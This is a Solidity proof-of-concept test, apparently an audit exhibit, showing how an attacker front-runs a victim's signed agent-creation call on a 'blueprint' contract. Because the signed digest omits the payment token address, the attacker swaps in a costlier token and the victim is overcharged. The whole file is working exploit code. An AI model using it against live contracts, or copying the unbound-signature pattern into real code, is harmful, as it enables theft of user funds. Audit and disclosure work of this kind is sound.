// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L08b1_r3 is ExhibitHarness {
    MockERC20 internal token2;
    address internal victim;
    address internal attacker;
    address internal feeWallet;
    uint256 internal constant COST1 = 100e18;
    uint256 internal constant COST2 = 1000e18;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        token2 = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST1);
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), COST2);

        mockToken.mint(victim, COST1);
        token2.mint(victim, COST2);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), COST1);
        token2.approve(address(blueprint), COST2);
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("victim_loss_amount", COST2);

        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Prove the signature is the victim's and does not bind tokenAddress.
        assertEq(blueprint.getSignerAddress(digest, sig), victim, "sig not from victim");

        uint256 beforeToken2 = token2.balanceOf(victim);
        uint256 beforeMock = mockToken.balanceOf(victim);
        uint256 beforeFee = token2.balanceOf(feeWallet);

        // Attacker front-runs the victim's pending call, substituting token2 for the
        // victim's intended mockToken. The digest does not cover tokenAddress, so the
        // victim's signature is accepted and the victim is charged the attacker-chosen token.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, address(0), serverURL, address(token2), sig
        );

        assertTrue(requestID != bytes32(0), "agent not created");
        assertEq(beforeToken2 - token2.balanceOf(victim), COST2, "victim not charged attacker-chosen token");
        assertEq(token2.balanceOf(feeWallet) - beforeFee, COST2, "fee not collected in attacker-chosen token");
        assertEq(beforeMock - mockToken.balanceOf(victim), 0, "victim charged intended token");
    }
}
